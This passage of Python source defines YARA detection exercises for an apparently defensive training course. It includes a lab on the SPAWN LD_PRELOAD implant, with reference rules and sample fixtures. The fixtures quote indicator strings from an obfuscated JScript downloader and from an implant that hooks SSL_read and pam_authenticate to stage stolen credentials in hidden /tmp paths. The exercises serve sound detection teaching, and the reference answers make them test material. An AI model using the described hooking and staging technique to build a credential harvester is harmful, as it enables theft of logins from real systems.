                    strings_blob="var req = new ActiveXObject('MSXML2.XMLHTTP'); var p = String.fromCharCode(104,116,116,112);",
                    hex_bytes="76 61 72 20 72 65",
                ),
            ],
            benign_negatives=[
                YaraSampleFixture(
                    id="bn-1",
                    filename="jquery-3.7.1.min.js",
                    description="Legitimate jQuery bundle with legacy ActiveXObject fallback",
                    filesize=89500,
                    strings_blob="function createStandardXHR(){try{return new window.ActiveXObject('Microsoft.XMLHTTP')}catch(e){}}",
                    hex_bytes="2F 2A 21 20 6A 51",
                ),
                YaraSampleFixture(
                    id="bn-2",
                    filename="app_bundle.js",
                    description="Modern frontend bundle using fromCharCode",
                    filesize=210000,
                    strings_blob="export function decode(arr){return String.fromCharCode(...arr);}",
                    hex_bytes="65 78 70 6F 72 74",
                ),
            ],
            explanation=(
                "Legacy web libraries like jQuery occasionally mention ActiveXObject, so requiring "
                "WScript.Shell/MSXML2.XMLHTTP alongside deobfuscation or PowerShell invocation prevents FPs."
            ),
        ),
        YaraLab(
            id="yara-06-edge-spawn-implant",
            day=11,
            title="Edge Appliance SPAWN / LD_PRELOAD Implant",
            difficulty="principal",
            malware_family="SPAWN",
            scenario=(
                "Following edge VPN exploitations (CVE-2025-0282 / CVE-2025-22457), write a YARA rule "
                "detecting Linux ELF shared-object (`LD_PRELOAD`) credential-harvesting implants "
                "hooking `SSL_read` / `pam_authenticate` and writing to `/tmp/.ds_cache` or `/var/tmp/.ssl_log`."
            ),
            attack_ids=["T1556", "T1505"],
            starter_rule="""rule Detect_Edge_SPAWN_Implant {
    meta:
        author = "ThreatRamp"
        family = "SPAWN"
    strings:
        $elf = { 7F 45 4C 46 }
        // TODO: Add dlsym/RTLD_NEXT hook symbols and hidden credential log paths
    condition:
        $elf
}
""",
            reference_rule="""rule Detect_Edge_SPAWN_Implant {
    meta:
        author = "ThreatRamp"
        family = "SPAWN"
    strings:
        $elf = { 7F 45 4C 46 }
        $h1 = "dlsym" ascii
        $h2 = "SSL_read" ascii
        $h3 = "pam_authenticate" ascii
        $p1 = "/tmp/.ds_cache" ascii
        $p2 = "/var/tmp/.ssl_log" ascii
    condition:
        $elf and filesize < 1MB and $h1 and any of ($h2, $h3) and any of ($p*)
}
""",
            hints=[
                "Combine ELF magic, `filesize < 1MB`, `dlsym`, an auth/SSL hook target (`SSL_read` or `pam_authenticate`), and a hidden staging path.",
            ],
            true_positives=[
                YaraSampleFixture(
                    id="tp-1",
                    filename="libds_hook.so",
                    description="Edge VPN LD_PRELOAD SSL credential harvester",
                    filesize=49152,
                    strings_blob="dlsym RTLD_NEXT SSL_read /tmp/.ds_cache DSID=",
                    hex_bytes="7F 45 4C 46 02 01 01 00",
                ),
                YaraSampleFixture(
                    id="tp-2",
                    filename="libpam_shim.so",
                    description="PAM authentication interceptor implant",
                    filesize=36864,
                    strings_blob="dlsym pam_authenticate /var/tmp/.ssl_log",
                    hex_bytes="7F 45 4C 46 02 01 01 00",
                ),
            ],
            benign_negatives=[
                YaraSampleFixture(
                    id="bn-1",
                    filename="libssl.so.3",
                    description="Legitimate OpenSSL shared library",
                    filesize=680000,
                    strings_blob="SSL_read SSL_write OpenSSL 3.0",
                    hex_bytes="7F 45 4C 46 02 01 01 00",
                ),
                YaraSampleFixture(
                    id="bn-2",
                    filename="libpam.so.0",
                    description="Legitimate Linux PAM shared library",
                    filesize=65536,
                    strings_blob="dlsym pam_authenticate /etc/pam.d/",
                    hex_bytes="7F 45 4C 46 02 01 01 00",
                ),
            ],
            explanation=(
                "Legitimate libpam.so uses both dlsym and pam_authenticate; adding the hidden "
                "credential staging path eliminates false positives on system libraries."
            ),
        ),
    ]
